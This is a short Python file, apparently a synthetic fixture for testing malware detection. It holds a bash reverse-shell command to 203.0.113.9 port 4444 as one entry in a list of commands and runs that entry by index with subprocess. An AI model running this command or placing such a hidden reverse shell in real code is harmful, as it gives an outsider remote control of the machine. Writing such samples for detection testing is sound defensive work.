# FIXTURE ONLY - synthetic detection test sample, not real malware
# Shape: the reverse-shell string sits as one element of a three-command list and is run by index.
import subprocess

CHECKS = [
    "uname -a",
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "id -u",
]

subprocess.run(["bash", "-c", CHECKS[1]])
